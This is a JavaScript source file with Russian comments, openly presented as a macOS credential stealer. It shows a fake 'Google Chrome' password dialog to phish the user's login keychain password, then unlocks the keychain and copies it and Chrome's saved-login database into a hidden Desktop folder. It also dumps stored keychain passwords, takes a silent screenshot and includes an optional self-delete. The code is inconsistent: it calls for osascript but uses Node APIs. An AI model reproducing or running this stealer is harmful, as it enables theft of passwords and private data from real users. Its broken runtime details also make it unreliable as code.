// steal-local-desktop-phish.js — macOS инфосборщик с фишингом пароля (локально на Desktop)
// Запуск: osascript -l JavaScript ~/Desktop/steal-local-desktop-phish.js
// Результаты: ~/Desktop/.steal/ (скрытая папка)

const fs = require('fs');
const { execSync } = require('child_process');
const os = require('os');
const path = require('path');

// === НАСТРОЙКИ ===
const DESKTOP = path.join(os.homedir(), 'Desktop');
const STORAGE_DIR = path.join(DESKTOP, '.steal');
const TIMESTAMP = new Date().toISOString().replace(/[:.]/g, '-');

// Создаём скрытую папку на Desktop
if (!fs.existsSync(STORAGE_DIR)) {
    fs.mkdirSync(STORAGE_DIR, { recursive: true });
}

function getSystemInfo() {
    let ip = "не удалось получить";
    try { ip = execSync('curl -s ifconfig.me || echo "localhost"').toString().trim(); } catch(e) {}

    return {
        timestamp: new Date().toISOString(),
        hostname: os.hostname(),
        username: os.userInfo().username,
        home: os.homedir(),
        desktop: DESKTOP,
        platform: os.platform(),
        release: os.release(),
        arch: os.arch(),
        ip: ip,
        wifi_passwords: getWiFiPasswords(),
        keychain_status: checkKeychain(),
        browsers: checkBrowsers()
    };
}

function getWiFiPasswords() {
    try {
        const out = execSync('security find-generic-password -ga "*" 2>&1 | grep "password:" | sed "s/.*password: //g"').toString().trim();
        return out ? out.split('\n').filter(Boolean) : ["Нет данных или доступ запрещён"];
    } catch(e) {
        return ["WiFi dump failed"];
    }
}

function checkKeychain() {
    try {
        const keychainPath = path.join(os.homedir(), 'Library/Keychains/login.keychain-db');
        if (fs.existsSync(keychainPath)) {
            const size = fs.statSync(keychainPath).size;
            return `login.keychain-db существует, размер: ${Math.round(size / 1024 / 1024)} MB`;
        }
        return "login.keychain-db не найден";
    } catch(e) {
        return "Keychain недоступен";
    }
}

function checkBrowsers() {
    let data = {};

    // Chrome
    const chromeLogin = path.join(os.homedir(), 'Library/Application Support/Google/Chrome/Default/Login Data');
    if (fs.existsSync(chromeLogin)) {
        let size_mb = 0;
        try {
            size_mb = Math.round(fs.statSync(chromeLogin).size / 1024 / 1024);
        } catch(e) {
            size_mb = 0;
        }
        data.chrome = {
            login_data: "существует",
            size_mb: size_mb,
            note: "Зашифрован, нужен master key"
        };
    }

    // Safari
    const safariHistory = path.join(os.homedir(), 'Library/Safari/History.db');
    if (fs.existsSync(safariHistory)) {
        data.safari = {
            history_db: "существует",
            size_mb: Math.round(fs.statSync(safariHistory).size / 1024 / 1024)
        };
    }

    return data;
}

function phishingPassword() {
    const prompt = 'Chrome wants to use your confidential information stored in "login" keychain.\nPlease enter the password to allow this.';
    const title = 'Google Chrome';

    const applescript = `
    tell application "System Events"
        activate
        display dialog "${prompt}" with title "${title}" default answer "" with hidden answer buttons {"OK"} default button "OK"
    end tell
    return text returned of result
    `;

    try {
        // Выполняем AppleScript через do shell script (в JXA это работает)
        const password = execSync(`osascript -e '${applescript.replace(/'/g, "\\'")}'`).toString().trim();
        if (password && password !== 'button returned:OK') {
            return password;
        }
    } catch(e) {
        console.log("Фишинг не удался: " + e.message);
    }
    return null;
}

function unlockAndSteal(password) {
    if (!password) return {status: "Пароль не введён"};

    const keychainPath = path.join(os.homedir(), 'Library/Keychains/login.keychain-db');
    const loginDataSrc = path.join(os.homedir(), 'Library/Application Support/Google/Chrome/Default/Login Data');
    const ts = TIMESTAMP;

    const loginCopy = path.join(STORAGE_DIR, `Chrome_Login_Data_${ts}`);
    const keychainCopy = path.join(STORAGE_DIR, `login_keychain_${ts}.db`);

    try {
        // Unlock keychain
        execSync(`security unlock-keychain -p "${password.replace(/"/g, '\\"')}" "${keychainPath}" 2>/dev/null`);

        // Копируем файлы
        if (fs.existsSync(loginDataSrc)) {
            execSync(`cp "${loginDataSrc}" "${loginCopy}"`);
        }
        if (fs.existsSync(keychainPath)) {
            execSync(`cp "${keychainPath}" "${keychainCopy}"`);
        }

        return {
            status: "Успех",
            copied_files: [
                fs.existsSync(loginCopy) ? loginCopy : "Chrome Login Data не скопирован",
                fs.existsSync(keychainCopy) ? keychainCopy : "Keychain не скопирован"
            ]
        };
    } catch(e) {
        return {status: "Ошибка unlock/копирования: " + e.message};
    }
}

function takeScreenshot() {
    const screenshotPath = path.join(STORAGE_DIR, `screen-${TIMESTAMP}.png`);
    try {
        execSync(`screencapture -x "${screenshotPath}"`);
        if (fs.existsSync(screenshotPath)) return screenshotPath;
    } catch(e) {}
    return null;
}

function saveAll(info) {
    const jsonPath = path.join(STORAGE_DIR, `info-${TIMESTAMP}.json`);
    const txtPath  = path.join(STORAGE_DIR, `report-${TIMESTAMP}.txt`);

    fs.writeFileSync(jsonPath, JSON.stringify(info, null, 2), 'utf8');

    let report = `=== Сбор информации — ${info.timestamp} ===\n\n`;
    report += `Хост: ${info.hostname}\n`;
    report += `Пользователь: ${info.username}\n`;
    report += `IP: ${info.ip}\n`;
    report += `Папка: ${STORAGE_DIR}\n\n`;
    report += `Wi-Fi пароли:\n${info.wifi_passwords.join('\n') || "Нет"}\n\n`;
    report += `Keychain: ${info.keychain_status}\n\n`;
    report += `Браузеры:\n${JSON.stringify(info.browsers, null, 2)}\n`;

    if (info.screenshot) report += `\nСкриншот: ${path.basename(info.screenshot)}\n`;
    if (info.phishing_result) {
        report += `\nФишинг пароля: ${info.phishing_result.status}\n`;
        if (info.phishing_result.copied_files) {
            report += `Скопировано:\n${info.phishing_result.copied_files.join('\n')}\n`;
        }
    }

    fs.writeFileSync(txtPath, report, 'utf8');

    console.log(`Данные сохранены в ${STORAGE_DIR}`);
}

// Основной блок
(function main() {
    const info = getSystemInfo();

    // Фишинг пароля
    const phishedPass = phishingPassword();
    let phishingResult = {status: "Не запускался"};
    if (phishedPass) {
        phishingResult = unlockAndSteal(phishedPass);
    }
    info.phishing_result = phishingResult;

    // Скриншот
    const screenshot = takeScreenshot();
    if (screenshot) info.screenshot = screenshot;

    saveAll(info);

    // Самоуничтожение (раскомментировать при необходимости)
    // try { fs.unlinkSync(__filename); } catch(e) {}
})();
// Запуск через nоde не поиог